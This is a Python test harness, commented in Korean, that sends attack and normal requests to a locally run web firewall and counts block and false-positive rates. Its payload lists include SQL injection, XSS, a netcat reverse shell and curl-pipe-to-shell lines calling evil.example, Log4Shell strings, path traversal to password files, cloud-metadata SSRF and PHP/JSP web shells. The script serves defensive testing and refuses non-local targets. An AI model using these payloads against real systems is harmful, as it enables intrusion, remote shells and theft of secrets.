#!/usr/bin/env python3
"""웹 방화벽 시험: 공격과 정상 요청을 보내 막은 비율과 잘못 막은 비율(오탐)을 센다.

    ACCESS_TOKEN=... python3 waf/attack.py http://localhost:8088

자기 컴퓨터에서 띄운 서버에만 보낸다(localhost 가 아니면 실행을 거부한다).
방화벽이 막은 것과 앱이 거절한 것은 응답 본문으로 구분한다(방화벽: nginx 의 403 HTML).
"""
import http.client
import json
import os
import random
import sys
import urllib.parse
import uuid

URL = urllib.parse.urlparse(sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8088")
if URL.hostname not in ("localhost", "127.0.0.1"):
    sys.exit("localhost 로만 보낼 수 있습니다.")
AUTH = {"Authorization": "Bearer " + os.environ.get("ACCESS_TOKEN", "")}
BROWSER = {"User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/131.0 Safari/537.36",
           "Accept": "application/json, text/plain, */*", "Host": "gyeol.example"}
JPG = bytes.fromhex("ffd8ffe000104a46494600010100000100010000")

ATTACKS = {
    "SQL 주입": ["1' OR '1'='1", "1 UNION SELECT user,password FROM mysql.user", "1; DROP TABLE users--", "1' AND SLEEP(5)-- -",
              "1 AND 1=(SELECT COUNT(*) FROM information_schema.tables)", "' OR 1=1#", "1/**/UNION/**/SELECT/**/1,2,3", "admin'--"],
    "스크립트 삽입(XSS)": ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg/onload=alert(1)>", "javascript:alert(document.cookie)",
                  "\"><iframe src=javascript:alert(1)>", "<body onpageshow=alert(1)>"],
    "명령 실행": ["; cat /etc/passwd", "| nc 10.0.0.1 4444 -e /bin/sh", "$(curl http://evil.example/x.sh|sh)", "`id`", "&& wget http://evil.example/a",
              "${jndi:ldap://evil.example/a}", "${${lower:j}ndi:ldap://evil.example/a}", "T(java.lang.Runtime).getRuntime().exec('id')"],
    "파일 훔쳐보기": ["../../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd", "/proc/self/environ", "....//....//etc/shadow", "file:///etc/passwd"],
    "내부 서버 접근(SSRF)": ["http://169.254.169.254/latest/meta-data/", "http://metadata.google.internal/computeMetadata/v1/", "http://127.0.0.1:3306/", "gopher://127.0.0.1:6379/_FLUSHALL"],
}
SCANNERS = ["sqlmap/1.8", "Nikto/2.5.0", "masscan/1.3", "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)", "() { :;}; /bin/bash -c 'id'"]
PATHS = ["/.env", "/.git/config", "/wp-config.php.bak", "/api/..%2f..%2fetc/passwd", "/WEB-INF/web.xml", "/id_rsa"]
FILES = [("shell.php", b"<?php system($_GET['c']); ?>"), ("shell.jsp", b"<% Runtime.getRuntime().exec(request.getParameter(\"c\")); %>"), (".htaccess", b"AddType application/x-httpd-php .jpg")]


def send(method, path, headers=None, body=None):
    conn = http.client.HTTPConnection(URL.hostname, URL.port, timeout=30)
    try:
        conn.request(method, path, body, {**BROWSER, **(headers or {})})
        response = conn.getresponse()
        text = response.read(2000).decode("utf-8", "replace")
        return response.status, response.status == 403 and "nginx" in text
    except (BrokenPipeError, ConnectionError):
        return 0, False
    finally:
        conn.close()


def multipart(field, files):
    boundary = uuid.uuid4().hex
    parts = [f'--{boundary}\r\nContent-Disposition: form-data; name="{field}"; filename="{n}"\r\nContent-Type: image/jpeg\r\n\r\n'.encode() + d + b"\r\n"
             for n, d in files]
    return {**AUTH, "Content-Type": "multipart/form-data; boundary=" + boundary}, b"".join(parts) + f"--{boundary}--\r\n".encode()


def attacks():
    for kind, payloads in ATTACKS.items():
        for p in payloads:
            yield kind, p, ("GET", "/api/mypage/image?imageId=" + urllib.parse.quote(p, safe="%"), AUTH)
            yield kind, "JSON " + p, ("POST", "/api/token/refresh", {"Content-Type": "application/json"}, json.dumps({"refreshToken": p}))
    for ua in SCANNERS:
        yield "공격 도구", ua, ("GET", "/api/mypage", {**AUTH, "User-Agent": ua})
    for p in PATHS:
        yield "숨은 파일 찾기", p, ("GET", p)
    for name, data in FILES:
        yield "악성 파일 업로드", name, ("POST", "/api/images/analyze", *multipart("image", [(name, data)]))


def normals():
    rnd = random.Random(1)
    photo = lambda size: JPG + rnd.randbytes(size) + b"\xff\xd9"
    code = lambda: "".join(rnd.choices("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_", k=86))
    token = AUTH["Authorization"][7:]
    for name in ("드론 사진.jpg", "IMG_2041 (1).JPG", "O'Brien's drone.jpg", "select-best from trip.jpg", "a;b & c=1.png", "2026-12-24 오후 3.10.22.jpg"):
        yield "사진 올리기", name, ("POST", "/api/images/analyze", *multipart("image", [(name, photo(60_000))]))
    for i in range(25):
        yield "사진 올리기", f"무작위 {i}", ("POST", "/api/images/analyze", *multipart("image", [(f"{i}.jpg", photo(200_000))]))
    yield "사진 올리기", "9MB", ("POST", "/api/images/analyze", *multipart("image", [("big.jpg", photo(9_000_000))]))
    yield "사진 여러 장", "3장", ("POST", "/api/images/analyze-multiple", *multipart("images", [(f"{i}.jpg", photo(50_000)) for i in range(3)]))
    for i in range(20):
        yield "카카오 로그인", f"코드 {i}", ("GET", "/api/oauth/kakao/callback?code=" + code())
    for i in range(5):
        yield "토큰 재발급", str(i), ("POST", "/api/token/refresh", {"Content-Type": "application/json"}, json.dumps({"refreshToken": token}))
    yield "마이페이지", "내 정보", ("GET", "/api/mypage", AUTH)
    yield "마이페이지", "쿠키 로그인", ("GET", "/api/mypage", {"Cookie": "accessToken=" + token})
    yield "마이페이지", "목록", ("GET", "/api/mypage/images?page=1&size=10", AUTH)
    yield "마이페이지", "개수", ("GET", "/api/mypage/images/count", AUTH)
    yield "마이페이지", "사진 삭제", ("DELETE", "/api/mypage/image/999999", AUTH)
    yield "기타", "CORS 사전 요청", ("OPTIONS", "/api/mypage/image/1", {"Origin": "http://localhost:3000", "Access-Control-Request-Method": "DELETE"})
    yield "기타", "상태 확인", ("GET", "/actuator/health", {"User-Agent": "GoogleHC/1.0"})
    yield "기타", "로그아웃", ("POST", "/api/token/logout", {**AUTH, "Origin": "http://localhost:3000"})


def run(title, requests, blocked_is_good):
    counts, wrong = {}, []
    for kind, name, args in requests:
        status, blocked = send(*args)
        total = counts.setdefault(kind, [0, 0])
        total[0] += 1
        total[1] += blocked
        if blocked != blocked_is_good:
            wrong.append(f"{kind} | {name} → {status}")
    total, blocked = (sum(c[i] for c in counts.values()) for i in (0, 1))
    print(f"\n[{title}] {total}건 중 {blocked}건 차단 ({blocked / total:.1%})")
    for kind, (n, b) in counts.items():
        print(f"  {kind}: {b}/{n}")
    if wrong and os.environ.get("VERBOSE"):
        print("  " + ("놓친 공격:" if blocked_is_good else "잘못 막은 정상 요청:"))
        print("\n".join("    " + w for w in wrong))
    return len(wrong)


if __name__ == "__main__":
    run("공격", attacks(), True)
    sys.exit(1 if run("정상 요청", normals(), False) else 0)
